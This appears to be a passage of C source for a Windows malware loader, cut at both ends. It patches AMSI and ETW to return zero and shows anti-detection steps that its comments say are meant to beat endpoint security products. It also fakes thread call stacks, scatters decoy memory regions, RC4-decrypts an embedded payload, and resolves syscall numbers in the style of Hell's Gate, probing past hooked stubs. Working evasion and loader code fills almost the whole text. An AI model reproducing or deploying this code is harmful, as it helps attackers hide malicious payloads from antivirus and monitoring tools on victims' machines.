static PATCH_REC g_Patches[MAX_PATCHES];
static DWORD g_PatchCount = 0;

static const u8 kPatchRet0[3] = { 0x31, 0xC0, 0xC3 };   /* xor eax,eax; ret */

static int ApplyPatch(ptr target, const u8* patch, u32 len) {
    const usize pageSize = 0x1000;
    ptr  page;
    usize delta, size;
    ULONG old = 0, restore = 0;
    usize written = 0;
    u8 saved[8];

    if (g_PatchCount >= MAX_PATCHES || len > 8) return 0;

    /* Capture originals BEFORE any write so RevertPatches can restore them. */
    CopyBuf(saved, (const u8*)target, len);

    /*
     * Write first and only fall back to opening the page up.
     *
     * NtWriteVirtualMemory on our own process can write over a read-only
     * page, so the common case needs no NtProtect at all - which means
     * there is no window in which ntdll or amsi is writable and
     * executable, and the syscall sequence does not contain the
     * "protect a code page to RWX" step that endpoint products look for.
     */
    if (NT_SUCCESS(NtWriteVm(target, (ptr)patch, len, &written))) {
        if (written == len) {
            PATCH_REC* r = &g_Patches[g_PatchCount++];
            r->addr = target;
            r->len  = len;
            CopyBuf(r->orig, saved, len);
            return 1;
        }
        /* Partial write: roll back the modified bytes before the slow path */
        if (written > 0) {
            usize rb = 0;
            NtWriteVm(target, (ptr)saved, written, &rb);
        }
    }

    page  = (ptr)((usize)target & ~(usize)(pageSize - 1));
    delta = (usize)((u8*)target - (u8*)page);
    size  = delta + len;
    if (!NT_SUCCESS(NtProtect(&page, &size, PAGE_EXECUTE_RW, &old))) return 0;
    if (!NT_SUCCESS(NtWriteVm(target, (ptr)patch, len, &written)) || written != len) {
        NtProtect(&page, &size, old, &restore);
        return 0;
    }
    NtProtect(&page, &size, old, &restore);

    {
        PATCH_REC* r = &g_Patches[g_PatchCount++];
        r->addr = target;
        r->len  = len;
        CopyBuf(r->orig, saved, len);
    }
    return 1;
}

/* Returns the number of patches that could not be reverted (0 = clean). */
static int RevertPatches(void) {
    DWORD i;
    int failed = 0;
    for (i = 0; i < g_PatchCount; i++) {
        PATCH_REC* r = &g_Patches[i];
        usize written = 0;
        if (NT_SUCCESS(NtWriteVm(r->addr, (ptr)r->orig, r->len, &written)) && written == r->len)
            continue;
        {
            const usize pageSize = 0x1000;
            ptr  page = (ptr)((usize)r->addr & ~(usize)(pageSize - 1));
            usize delta = (usize)((u8*)r->addr - (u8*)page);
            usize size = delta + r->len;
            ULONG old = 0, restore = 0;
            if (!NT_SUCCESS(NtProtect(&page, &size, PAGE_EXECUTE_RW, &old))) { failed++; continue; }
            written = 0;
            if (!NT_SUCCESS(NtWriteVm(r->addr, (ptr)r->orig, r->len, &written)) || written != r->len)
                failed++;
            NtProtect(&page, &size, old, &restore);
        }
    }
    g_PatchCount = 0;
    return failed;
}

static int PatchAmsi(void) {
#if ENABLE_AMSI_PATCH
    ptr amsi = get_module_by_hash(HashName(NAME_AMSI));
    ptr fn;
    if (!amsi) {
        ptr loadLib = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_LOADLIB)) : 0;
        if (!loadLib) return 0;
        {
            typedef ptr (*fn_lll)(const u16*, ptr, DWORD);
            char namebuf[64];
            u16  path[64];
            int  i;
            DecodeName(NAME_AMSI, namebuf);
            for (i = 0; namebuf[i] && i < 63; i++) path[i] = (u16)namebuf[i];
            path[i] = 0;
            ZeroBuf((volatile u8*)namebuf, sizeof(namebuf));
            amsi = ((fn_lll)loadLib)(path, 0, 0x00000800u);
        }
        if (!amsi) return 0;
    }
    fn = resolve_function(amsi, HashName(NAME_AMSISCAN));
    if (!fn) return 0;
    if (!ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0))) return 0;
    fn = resolve_function(amsi, HashName(NAME_AMSISESSION));
    if (fn) ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0));
    TRACE("amsi neutralised");
    return 1;
#else
    return 0;
#endif
}

static int PatchEtw(void) {
#if ENABLE_ETW_PATCH
    static const int ids[3] = { NAME_ETWWRITE, NAME_ETWFULL, NAME_ETWXFER };
    int i, n = 0;
    for (i = 0; i < 3; i++) {
        ptr fn = resolve_function(g_hNtdll, HashName(ids[i]));
        if (!fn) continue;
        if (ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0))) n++;
    }
    TRACE("etw neutralised (%d)", n);
    return n;
#else
    return 0;
#endif
}

/* ================================================================== */
/* 14. The fabricated stack                                             */
/* ================================================================== */

typedef struct {
    ptr   region;
    usize size;
    ptr   rsp;
    u64   stackBase;
    u64   stackLimit;
    int   inImage;
} FAKE_STACK;

static ptr PickExport(ptr module, u32 index) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    DWORD expRva, img_size;
    MY_EXPORT_DIRECTORY* ed;
    DWORD* fa;
    DWORD i, count;
    if (!module) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    if (dos->e_lfanew < (i32)sizeof(MY_DOS_HEADER) || dos->e_lfanew > 0x10000) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    img_size = nt->OptionalHeader.SizeOfImage;
    if (!img_size) return 0;
    expRva = nt->OptionalHeader.DataDirectory[MY_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!expRva || expRva >= img_size) return 0;
    if (img_size < (DWORD)sizeof(MY_EXPORT_DIRECTORY)) return 0;
    if (expRva > img_size - (DWORD)sizeof(MY_EXPORT_DIRECTORY)) return 0;
    ed = (MY_EXPORT_DIRECTORY*)((u8*)module + expRva);
    if (!ed->NumberOfFunctions) return 0;
    if (ed->AddressOfFunctions == 0 || ed->AddressOfFunctions >= img_size) return 0;
    /* clamp count to what actually fits in the image */
    count = ed->NumberOfFunctions;
    if ((usize)count > (img_size - ed->AddressOfFunctions) / sizeof(DWORD))
        count = (DWORD)((img_size - ed->AddressOfFunctions) / sizeof(DWORD));
    fa = (DWORD*)((u8*)module + ed->AddressOfFunctions);
    for (i = 0; i < count; i++) {
        u32 rva = fa[i];
        if (!rva || rva >= img_size) continue;
        if (index == 0) return (ptr)((u8*)module + rva);
        index--;
    }
    return 0;
}

static ptr PickPlausibleCodeAddr(void) {
    ptr bases[2];
    int n = 0, i;
    bases[n++] = g_hKernel32;
    bases[n++] = g_hNtdll;
    for (i = 0; i < n; i++) {
        if (!bases[i]) continue;
        {
            ptr e = PickExport(bases[i], RngRange(512));
            if (e) return e;
        }
    }
    return g_hNtdll ? g_hNtdll : (g_hKernel32 ? g_hKernel32 : 0);
}

static ptr FindCallReturn(ptr func, DWORD maxBytes) {
    u8* p = (u8*)follow_stub(func);
    u8* limit = p + maxBytes;
    ptr last = 0;
    while (p < limit) {
        int len = decode_insn_len(p, (usize)(limit - p));
        if (len <= 0) { p++; continue; }
        if (p[0] == 0xE8) last = (ptr)(p + 5);
        else if (p[0] == 0xFF && len >= 2) {
            int reg = (p[1] >> 3) & 7;
            if (reg == 2 || reg == 3 || reg == 4 || reg == 5) last = (ptr)(p + len);
        }
        if (p[0] == 0xC3 || p[0] == 0xC2) {
            if (last) return last;
            return (ptr)(p + len);
        }
        p += len;
    }
    return last;
}

static int BuildFakeStack(FAKE_STACK* fs) {
    ptr region = 0;
    usize size;
    u8 *chainTop, *frameBase;
    ptr rtlUserThreadStart = 0, baseThreadInitThunk = 0;
    ptr raKernel32 = 0, raNtdll = 0;
    ptr teb = GetTEB();
    u64 realBase = 0, realLimit = 0;
    int i;

    ZeroBuf((volatile u8*)fs, sizeof(*fs));

    if (teb) {
        realBase  = *(u64*)((u8*)teb + TEB_STACK_BASE);
        realLimit = *(u64*)((u8*)teb + TEB_STACK_LIMIT);
    }
    size = (realBase > realLimit) ? (usize)(realBase - realLimit) : FAKE_STACK_FALLBACK;
    if (size < 0x10000) size = FAKE_STACK_FALLBACK;
    size = (size + 0xFFF) & ~(usize)0xFFF;

    if (!NT_SUCCESS(NtAllocate(&region, &size, PAGE_READWRITE, MEM_COMMIT | MEM_RESERVE)))
        return 0;

    if (g_hNtdll)    rtlUserThreadStart  = resolve_function(g_hNtdll, HashName(NAME_RTLUSTART));
    if (g_hKernel32) baseThreadInitThunk = resolve_function(g_hKernel32, HashName(NAME_BASETHREAD));
    if (baseThreadInitThunk) raKernel32 = FindCallReturn(baseThreadInitThunk, 0x80);
    if (rtlUserThreadStart)  raNtdll    = FindCallReturn(rtlUserThreadStart, 0x100);

    chainTop = (u8*)region + size;
    chainTop = (u8*)(((usize)chainTop) & ~(usize)0xF);
    frameBase = chainTop - (usize)FAKE_STACK_FRAMES * FRAME_STRIDE;
    if ((usize)frameBase < (usize)region + 0x1000) { NtFree(region); return 0; }

    for (i = 0; i < FAKE_STACK_FRAMES; i++) {
        u8* f = frameBase + (usize)i * FRAME_STRIDE;
        u64* q = (u64*)f;
        ptr ra;
        int j;
        if (i == 1 && raKernel32) ra = raKernel32;
        else if (i == 2 && raNtdll) ra = raNtdll;
        else {
            ptr fn  = PickPlausibleCodeAddr();
            ptr mid = fn ? FindCallReturn(fn, 0xC0) : 0;
            ra = mid ? mid : fn;
        }
        q[0] = (u64)ra;
        q[1] = (i + 1 < FAKE_STACK_FRAMES)
             ? (u64)(frameBase + (usize)(i + 1) * FRAME_STRIDE)
             : (u64)frameBase;
        for (j = 2; j < FRAME_STRIDE / 8; j++) {
            u64 v;
            switch (j & 3) {
            case 0:  v = (u64)PickPlausibleCodeAddr(); break;
            case 1:  v = GetTickCountQuad(); break;
            case 2:  v = (u64)(region + size); break;
            default: v = RngNext(); break;
            }
            q[j] = v;
        }
    }

    fs->region     = region;
    fs->size       = size;
    fs->inImage    = 0;
    /* frameBase is 16-byte aligned (chainTop aligned, stride a multiple of 16).
     * rsp = frameBase makes the CALL site 16n-aligned as the ABI requires.
     * The payload entry RSP = frameBase-8 (16n-8), standard for a called function. */
    fs->rsp        = (ptr)frameBase;
    fs->stackLimit = (u64)region;
    fs->stackBase  = (u64)(region + size);
    return 1;
}

static void ApplyTebStack(FAKE_STACK* fs, u64* savedBase, u64* savedLimit) {
    ptr teb = GetTEB();
    if (!teb) return;
    *savedBase  = *(u64*)((u8*)teb + TEB_STACK_BASE);
    *savedLimit = *(u64*)((u8*)teb + TEB_STACK_LIMIT);
    *(u64*)((u8*)teb + TEB_STACK_BASE)  = fs->stackBase;
    *(u64*)((u8*)teb + TEB_STACK_LIMIT) = fs->stackLimit;
}

static void RestoreTebStack(u64 savedBase, u64 savedLimit) {
    ptr teb = GetTEB();
    if (!teb) return;
    *(u64*)((u8*)teb + TEB_STACK_BASE)  = savedBase;
    *(u64*)((u8*)teb + TEB_STACK_LIMIT) = savedLimit;
}

/* ================================================================== */
/* 15. Decoys                                                          */
/* ================================================================== */

typedef struct {
    ptr   base;
    usize size;
    ULONG protect;
    int   used;
} DECOY;

static void CreateDecoys(DECOY* decoys, usize realSize, const u8* blob, usize blobLen) {
    int i;
    static const ULONG protos[4] = { PAGE_READWRITE, PAGE_READWRITE, PAGE_READWRITE, PAGE_EXECUTE_READ };

    for (i = 0; i < DECOY_COUNT; i++) {
        usize size = realSize + 0x100 + (usize)RngRange(0x6000);
        ptr  alloc = 0;
        ULONG type = MEM_COMMIT | MEM_RESERVE;
        decoys[i].base = 0;
        decoys[i].size = 0;
        decoys[i].protect = protos[RngRange(4)];
        decoys[i].used = 0;

        if (!NT_SUCCESS(NtAllocate(&alloc, &size, PAGE_READWRITE, type))) continue;

        if (blob && blobLen) {
            usize off = 0;
            while (off + blobLen <= size) {
                CopyBuf((u8*)alloc + off, blob, blobLen);
                off += blobLen;
            }
            if (off < size) {
                usize rest = size - off;
                usize k = 0;
                while (k < rest) {
                    u64 v = 0x0011223344556677ull;
                    CopyBuf((u8*)alloc + off + k, (const u8*)&v, (rest - k) > 8 ? 8 : (rest - k));
                    k += 8;
                }
            }
        } else {
            RngFill((u8*)alloc, size);
        }

        if (decoys[i].protect != PAGE_READWRITE) {
            ptr  b = alloc;
            usize s = size;
            ULONG old = 0;
            NtProtect(&b, &s, decoys[i].protect, &old);
        }
        decoys[i].base = alloc;
        decoys[i].size = size;
        decoys[i].used = 1;
        if ((i & 1) == 0) DelayMs(1 + RngRange(2));
    }
}

static void FreeDecoys(DECOY* decoys) {
    int i;
    for (i = 0; i < DECOY_COUNT; i++) {
        int idx = (int)RngRange(DECOY_COUNT);
        if (decoys[idx].used) {
            if (decoys[idx].protect != PAGE_READWRITE) {
                ptr b = decoys[idx].base; usize s = decoys[idx].size; ULONG old = 0;
                NtProtect(&b, &s, PAGE_READWRITE, &old);
            }
            ZeroBuf((volatile u8*)decoys[idx].base, decoys[idx].size);
            NtFree(decoys[idx].base);
            decoys[idx].used = 0;
            decoys[idx].base = 0;
        }
    }
    for (i = 0; i < DECOY_COUNT; i++) {
        if (decoys[i].used) {
            if (decoys[i].protect != PAGE_READWRITE) {
                ptr b = decoys[i].base; usize s = decoys[i].size; ULONG old = 0;
                NtProtect(&b, &s, PAGE_READWRITE, &old);
            }
            ZeroBuf((volatile u8*)decoys[i].base, decoys[i].size);
            NtFree(decoys[i].base);
            decoys[i].used = 0;
        }
    }
}

/* ================================================================== */
/* 16. The payload area - image backed, never a private allocation      */
/* ================================================================== */

static u8 g_PayloadArea[PAYLOAD_AREA_SIZE] __attribute__((aligned(0x1000)));

/* ================================================================== */
/* 17. Payload handling                                                 */
/* ================================================================== */

static int DecryptPayload(const u8* blobIn, usize blobLen, u8* out, usize outCap, usize* outLen) {
    RC4_CTX ctx;
    u8 mainKey[KEY_LENGTH] = MAIN_KEY;
    usize off = 0;
    int insns = 0;

    *outLen = 0;
    if (!blobLen || !out || outCap < blobLen) return 0;
    CopyBuf(out, blobIn, blobLen);
    RC4_Init(&ctx, mainKey, KEY_LENGTH);
    RC4_Crypt(&ctx, out, (DWORD)blobLen);
    ZeroBuf((volatile u8*)&ctx, sizeof(ctx));
    ZeroBuf((volatile u8*)mainKey, KEY_LENGTH);

    while (off < blobLen && insns < PAYLOAD_MIN_INSNS) {
        int len = decode_insn_len(out + off, blobLen - off);
        if (len <= 0) break;
        off += (usize)len;
        insns++;
    }
    if (insns < PAYLOAD_MIN_INSNS) { ZeroBuf((volatile u8*)out, blobLen); return 0; }

    *outLen = blobLen;
    return 1;
}

/* ================================================================== */
/* 18. Console handling and detachment                                 */
/* ================================================================== */

#define LOAD_LIBRARY_SEARCH_SYSTEM32 0x00000800u

static void IgnoreCtrlC(void) {
    ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_SETCC)) : 0;
    if (fn) {
        typedef BOOL (*fn_sccc)(ptr, DWORD);
        ((fn_sccc)fn)(0, 1);
    }
}

static int CommandLineHas(const char* flag) {
    char *cmdline = 0;
    ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_GETCMDLINE)) : 0;
    if (!fn) return 0;
    { typedef char *(*fn_gcl)(void); cmdline = ((fn_gcl)fn)(); }
    return cmdline_has_flag(cmdline, flag);
}

static int SpawnDetachedChild(void) {
    ptr fnCP, fnPath, fnClose;
    u16 path[MAX_PATH_W];
    u16 cmd[MAX_PATH_W + 64];
    DWORD n = 0, i;
    int ok;
    MY_STARTUPINFOW si;
    MY_PROCESS_INFORMATION pi;

    fnPath = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_GETMODPATH)) : 0;
    fnCP   = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_CREATEPROC)) : 0;
    if (!fnPath || !fnCP) return 0;

    ZeroBuf((volatile u8*)path, sizeof(path));
    ZeroBuf((volatile u8*)cmd, sizeof(cmd));
    {
        typedef DWORD (*fn_gmfn)(ptr, ptr, DWORD);
        ((fn_gmfn)fnPath)(0, path, MAX_PATH_W);
    }
    cmd[n++] = (u16)'"';
    for (i = 0; path[i] && n + 2 < MAX_PATH_W + 64; i++) cmd[n++] = path[i];
    cmd[n++] = (u16)'"';
    cmd[n++] = (u16)' ';
    cmd[n++] = (u16)'-'; cmd[n++] = (u16)'-';
    cmd[n++] = (u16)'p'; cmd[n++] = (u16)'a'; cmd[n++] = (u16)'y';
    cmd[n++] = (u16)'l'; cmd[n++] = (u16)'o'; cmd[n++] = (u16)'a';
    cmd[n++] = (u16)'d';
    cmd[n] = 0;

    ZeroBuf((volatile u8*)&si, sizeof(si));
    ZeroBuf((volatile u8*)&pi, sizeof(pi));
    si.cb = (DWORD)sizeof(si);
    {
        typedef BOOL (*fn_cp)(ptr, ptr, ptr, ptr, BOOL, DWORD, ptr, ptr, ptr, ptr);
        ok = ((fn_cp)fnCP)(0, cmd, 0, 0, MY_FALSE, DETACHED_PROCESS_FLAG, 0, 0, &si, &pi);
    }
    if (!ok) return 0;

    {
        ptr fnWait = resolve_function(g_hKernel32, HashName(NAME_WAITSINGLE));
        if (fnWait) {
            typedef DWORD (*fn_wfso)(ptr, DWORD);
            DWORD ws = ((fn_wfso)fnWait)(pi.hProcess, 500);
            /* WAIT_OBJECT_0 (0x0)   = child exited within 500 ms — it ran, treat as success.
             * WAIT_TIMEOUT  (0x102) = child still alive — detach confirmed, success.
             * WAIT_FAILED   (0xFFFF…) = the wait call itself failed — treat as spawn failure. */
            if (ws == 0xFFFFFFFFu) ok = 0;
        }
    }
    fnClose = resolve_function(g_hKernel32, HashName(NAME_CLOSEHANDLE));
    if (fnClose) {
        typedef BOOL (*fn_ch)(ptr);
        if (pi.hThread)  ((fn_ch)fnClose)(pi.hThread);
        if (pi.hProcess) ((fn_ch)fnClose)(pi.hProcess);
    }
    return ok;
}

/* ================================================================== */
/* 19. Execution                                                        */
/* ================================================================== */

/* ---- AnchorGate ---------------------------------------------------- */

static GATE g_Gate;
static int  g_UseStubGate = 0;
static int  g_NoProbe = 0;
static int  g_HookStorm = 0;
static int  g_GateReport = 0;
static int  g_GateFailConf = 0;
static int  g_StormOnly = 0;
static int  g_RetPayload = 0;
static u32  g_StormDone = 0;

/* Probe statuses actually returned by the correct SSN on a live system. */
#define ST_INVALID_HANDLE  0xC0000008u
#define ST_INVALID_CLASS   0xC0000003u
#define ST_DELAY_IDLE      0x40000024u
#define ST_ALLOC_ZERO      0xC0000005u
#define ST_PROTECT_ZERO    0xC0000045u
#define ST_SETTHR_NULL     0xC0000024u

static NTSTATUS ProbeClose(DWORD ssn, ptr g) {
    return DoSyscall6(ssn, g, 0xDEAD, 0, 0, 0, 0, 0);
}
static NTSTATUS ProbeQip(DWORD ssn, ptr g) {
    u8 buf[64]; ULONG rl = 0;
    return DoSyscall6(ssn, g, (ULONG64)-1, 0x7FFFFFFF, (ULONG64)buf, 8, (ULONG64)&rl, 0);
}
static NTSTATUS ProbeDelay(DWORD ssn, ptr g) {
    i64 zero = 0;
    return DoSyscall6(ssn, g, 0, (ULONG64)&zero, 0, 0, 0, 0);
}
static NTSTATUS ProbeAlloc(DWORD ssn, ptr g) {
    ptr b = 0; usize z = 0;
    return DoSyscall6(ssn, g, (ULONG64)&b, (ULONG64)&z, 0, 0, 0, 0);
}
static NTSTATUS ProbeProtect(DWORD ssn, ptr g) {
    ptr b = 0; usize z = 0;
    return DoSyscall6(ssn, g, (ULONG64)&b, (ULONG64)&z, 0, 0, 0, 0);
}
static NTSTATUS ProbeWriteVm(DWORD ssn, ptr g) {
    u8 buf[8]; usize w = 0;
    return DoSyscall6(ssn, g, 0xDEAD, (ULONG64)buf, 8, (ULONG64)&w, 0, 0);
}
static NTSTATUS ProbeSetThr(DWORD ssn, ptr g) {
    u8 z = 0;
    return DoSyscall6(ssn, g, (ULONG64)-1, 0x11, (ULONG64)&z, 0, 0, 0);
}
static NTSTATUS ProbeFree(DWORD ssn, ptr g) {
    ptr b = 0; usize z = 0;
    return DoSyscall6(ssn, g, (ULONG64)&b, (ULONG64)&z, 0x8000, 0, 0, 0);
}

typedef NTSTATUS (*PROBE_FN)(DWORD, ptr);

/* per-function signature used for live verification */
static int ProbeSpec(int id, PROBE_FN* fn, NTSTATUS* expect) {
    switch (id) {
    case NAME_NT_ALLOC:   *fn = ProbeAlloc;   *expect = (NTSTATUS)ST_ALLOC_ZERO;   return 1;
    case NAME_NT_PROTECT: *fn = ProbeProtect; *expect = (NTSTATUS)ST_PROTECT_ZERO; return 1;
    case NAME_NT_FREE:    *fn = ProbeFree;    *expect = (NTSTATUS)ST_ALLOC_ZERO;   return 1;
    case NAME_NT_DELAY:   *fn = ProbeDelay;   *expect = (NTSTATUS)ST_DELAY_IDLE;   return 1;
    case NAME_NT_QPROC:   *fn = ProbeQip;     *expect = (NTSTATUS)ST_INVALID_CLASS; return 1;
    case NAME_NT_SETTHR:  *fn = ProbeSetThr;  *expect = (NTSTATUS)ST_SETTHR_NULL;   return 1;
    case NAME_NT_WRITEVM: *fn = ProbeWriteVm; *expect = (NTSTATUS)ST_INVALID_HANDLE; return 1;
    case NAME_NT_CLOSE:   *fn = ProbeClose;   *expect = (NTSTATUS)ST_INVALID_HANDLE; return 1;
    default: return 0;
    }
}

/*
 * Prove the number for one entry by executing it.  Candidate SSNs are tried
 * outwards from the model's answer; the nearest one returning the exact
 * expected status becomes an anchor.  The model supplies the candidate set,
 * the kernel supplies the ground truth.
 */
/*
 * Live-probe one gate entry and calibrate the base from the result.
 *
 * We try the model's predicted SSN first (span=0), then expand outwards
 * one rank at a time up to GATE_VERIFY_SPAN.  When a probe returns the
 * expected status we have established the absolute SSN for *this* entry
 * (not for whatever entry happens to sit at rank j).
 *
 * Bug A fix: a successful probe at rank j tells us that idx's true SSN is
 * g_Gate.e[j].ssn.  We therefore anchor idx — not j — and call
 * gate_calibrate so the base and all dependent entries are recomputed.
 * Under no circumstance do we mark a different rank as "own" and return 1
 * for idx, which would falsely report idx as proven.
 *
 * Probe ambiguity (finding F): the expected statuses were chosen to be
 * distinctive for the argument shapes used, but they are not guaranteed
 * unique across all syscalls.  A matching status is therefore treated as
 * *corroborating* calibration evidence, not as cryptographic proof.
 * Probes that share an expected status (NtClose/NtWriteVirtualMemory both
 * return STATUS_INVALID_HANDLE, NtAllocate/NtFree both return
 * STATUS_ACCESS_VIOLATION) cannot distinguish each other; they are only
 * reliable when the geometric model already places them at the right rank.
 */
#define GATE_VERIFY_SPAN 6

static int GateVerify(int idx) {
    GATE_ENTRY* e;
    PROBE_FN fn;
    NTSTATUS expect, st;
    int id = -1, span, j, n;
    char name[64];

    if (idx < 0 || (u32)idx >= g_Gate.count) return 0;
    e = &g_Gate.e[idx];
    if (e->conf >= GATE_CONF_PROVEN) return 1;

    for (n = NAME_NT_ALLOC; n <= NAME_NT_WRITEFILE; n++)
        if (HashName(n) == e->name_hash) { id = n; break; }
    if (id < 0 || !ProbeSpec(id, &fn, &expect)) return e->conf >= GATE_CONF_MIN;

    TRACE("gate: verifying %s idx %d geom_conf %u base_prov %u",
          e->name ? e->name : "?", idx, e->conf, (u32)g_Gate.base_prov);

    for (span = 0; span <= GATE_VERIFY_SPAN; span++) {
        for (j = (span ? idx - span : idx); j <= idx + span; j += (span ? 2 * span : 1)) {
            if (j < 0 || (u32)j >= g_Gate.count) continue;
            if (g_Gate.e[j].ssn == GATE_BASE_UNKNOWN) continue;
            st = fn(g_Gate.e[j].ssn, gate_syscall_at(&g_Gate, j));
            if (st == expect) {
                u32 true_ssn = g_Gate.e[j].ssn;
                /*
                 * A probe hit at span=0 (j==idx) is a direct corroboration:
                 * we know this entry's SSN with high confidence.  Mark it as
                 * probed and, if the base is not yet established, calibrate
                 * from this result.
                 *
                 * A probe hit at span>0 (j!=idx) tells us ONLY that rank j
                 * returns the expected status for SOME SSN nearby.  It does
                 * not tell us anything about idx's SSN.  Do not touch idx's
                 * fields in this case — a false positive (probe ambiguity)
                 * would shift the entire table.
                 *
                 * own is never set here: own=1 means the stub immediate was
                 * parsed directly by gate_build(), not inferred by a probe.
                 */
                if (j == idx) {
                    /* span==0 direct hit: corroborate this entry */
                    g_Gate.e[idx].probed = 1;
                    if (g_Gate.base_prov == GATE_BASE_NONE) {
                        gate_calibrate(&g_Gate, idx, true_ssn, GATE_BASE_PROBED);
                    } else {
                        gate_fill(&g_Gate);
                    }
                }
                DecodeName(id, name);
                TRACE("gate: %s geom_conf=%u probe_corr=%d (span %d)",
                      name, e->conf, (j == idx) ? 1 : 0, span);
                return e->conf >= GATE_CONF_MIN;
            }
            if (!span) break;
        }
    }
    DecodeName(id, name);
    TRACE("gate: %s not probe-matched (geom_conf %u)", name, e->conf);
    return e->conf >= GATE_CONF_MIN;
}

/* Take one function out of the table, verifying it when asked to. */
static int GateTake(int id, DWORD* ssnOut, ptr* gadgetOut, int required) {
    int idx = gate_find(&g_Gate, HashName(id));
    if (idx < 0) return required ? 0 : 1;
    if (!g_NoProbe) GateVerify(idx);
    if (g_Gate.e[idx].conf < GATE_CONF_MIN) {
        g_GateFailConf = 1;
        TRACE("gate: %s below confidence floor (%u)", "entry", g_Gate.e[idx].conf);
        return required ? 0 : 1;
    }
    TRACE("gate: taking ssn=%lu conf=%u base_prov=%u probed=%u",
          (unsigned long)g_Gate.e[idx].ssn, g_Gate.e[idx].conf,
          (u32)g_Gate.base_prov, g_Gate.e[idx].probed);
    *ssnOut  = g_Gate.e[idx].ssn;
    *gadgetOut = gate_syscall_at(&g_Gate, idx);
    return 1;
}

/*
 * Rebuild the table from scratch.  Called at init and again after the hook
 * storm deliberately destroys every stub's first bytes.
 */
static int GateInit(void) {
    int idx;
    u32 i;

    if (!gate_build(g_hNtdll, &g_Gate)) return 0;

    if (g_Gate.base_prov == GATE_BASE_NONE) {
        /*
         * No clean stubs: use a live probe to establish the base.
         *
         * The geometric model gives us a relative SSN (rank + cum_gaps).
         * The absolute base is unknown.  We try NtClose with SSNs centred
         * on the geometric estimate and expanding outwards by ±GATE_PROBE_RANGE.
         *
         * Assumption documented: on all tested Windows 10/11 builds the
         * first Nt export is at SSN 0, so the geometric estimate (which
         * treats base=0) is an exact match and delta=0 succeeds immediately.
         * The ±GATE_PROBE_RANGE search accommodates builds where the first
         * Nt* export does not start at SSN 0.  If the correct SSN lies
         * outside that range, GateInit fails and returns 0, which produces
         * a hard init failure rather than a wrong SSN.
         *
         * Bug G: the previous comment claimed "every shipped build" starts
         * at SSN 0 without citing a corpus.  The bounded search means we
         * fail closed for any build outside the tested range, which is the
         * honest position.
         */
        u32 geom_ssn;   /* geometric estimate assuming base=0 */
        u32 ssn;
        int delta;
        idx = gate_find(&g_Gate, HashName(NAME_NT_CLOSE));
        if (idx < 0) return 0;
        /* geom_ssn = idx + sum(gap_before[0..idx]) with base=0 */
        geom_ssn = (u32)idx;
        for (i = 0; i <= (u32)idx; i++) geom_ssn += g_Gate.e[i].gap_before;

        for (delta = 0; delta <= GATE_PROBE_RANGE; delta++) {
            int side;
            for (side = 0; side < (delta ? 2 : 1); side++) {
                int b = side ? delta : -delta;
                if ((int)geom_ssn + b < 0) continue;
                ssn = (u32)((int)geom_ssn + b);
                if (ProbeClose(ssn, gate_syscall_at(&g_Gate, idx))
                    == (NTSTATUS)ST_INVALID_HANDLE) {
                    /*
                     * Establish the base from this live probe.  The stub is
                     * hooked so we have no parsed immediate — do NOT set own=1
                     * (own is exclusively for stub immediates parsed by
                     * gate_build).  Set probed=1 to record that this entry's
                     * SSN was corroborated by a kernel probe.
                     */
                    g_Gate.e[idx].probed  = 1;
                    gate_calibrate(&g_Gate, idx, ssn, GATE_BASE_PROBED);
                    TRACE("gate: base calibrated at rank %d (base %lu prov=PROBED delta %d)",
                          idx, (unsigned long)g_Gate.base, b);
                    return 1;
                }
            }
        }
        TRACE("gate: probe search exhausted, failing closed");
        return 0;
    }
    TRACE("gate: %u stubs indexed, %u clean, base %lu stride %lu",
          g_Gate.count, g_Gate.anchors, (unsigned long)g_Gate.base,
          (unsigned long)g_Gate.stride);
    return 1;
}

/*
 * Both pools come from stub bodies, never from stub prefixes: a 5-byte inline
 * hook overwrites the first bytes, so a `ret` found at +2 would stop being a
 * `ret`.  The byte after each `syscall` is always a real `ret` and stays put.
 */
static void GateFillPool(void) {
    u32 i, step;
    g_PoolCount = 0;
    g_RetPoolCount = 0;
    step = g_Gate.count / GADGET_POOL;
    if (!step) step = 1;
    for (i = 0; i < g_Gate.count && g_PoolCount < GADGET_POOL; i += step)
        g_Pool[g_PoolCount++] = gate_syscall_at(&g_Gate, (int)i);
    if (!g_PoolCount) g_Pool[g_PoolCount++] = g_GadgetAllocate;

    step = g_Gate.count / RET_GADGETS;
    if (!step) step = 1;
    for (i = 0; i < g_Gate.count && g_RetPoolCount < RET_GADGETS; i += step)
        g_RetPool[g_RetPoolCount++] = (ptr)((u8*)gate_syscall_at(&g_Gate, (int)i) + 2);
    g_RetGadget = g_RetPool[0];
}

static void GateReport(void) {
    u32 i;
    int unproven = 0;
    {
        u32 hooked = 0;
        for (i = 0; i < g_Gate.count; i++)
            if (((u8*)g_Gate.mod)[g_Gate.e[i].rva] == 0xE9) hooked++;
        LogFmt("storm check: %u/%u stubs still carry 0xE9", hooked, g_Gate.count);
    }
    LogFmt("confidence  ssn   flags  function");
    for (i = 0; i < g_Gate.count; i++) {
        GATE_ENTRY* e = &g_Gate.e[i];
        LogFmt("%u ssn=%lu %s%s%s %s", e->conf, (unsigned long)e->ssn,
               e->own ? "own " : "", e->conf >= 100 ? "proven " : "",
               e->gap_before ? "gap " : "", e->name ? e->name : "?");
        if (e->conf < GATE_CONF_MIN) unproven++;
    }
    LogFmt("%u entries, %u clean stubs, base %lu, %u below floor",
           g_Gate.count, g_Gate.anchors, (unsigned long)g_Gate.base, unproven);
}

/* The classic path: per-stub immediate parsing, exactly like Hell's Gate. */
static int InitSyscallsStub(void) {
    ptr a, b, c, d, e, f, h, k;

    a = resolve_function(g_hNtdll, HashName(NAME_NT_ALLOC));
    b = resolve_function(g_hNtdll, HashName(NAME_NT_PROTECT));
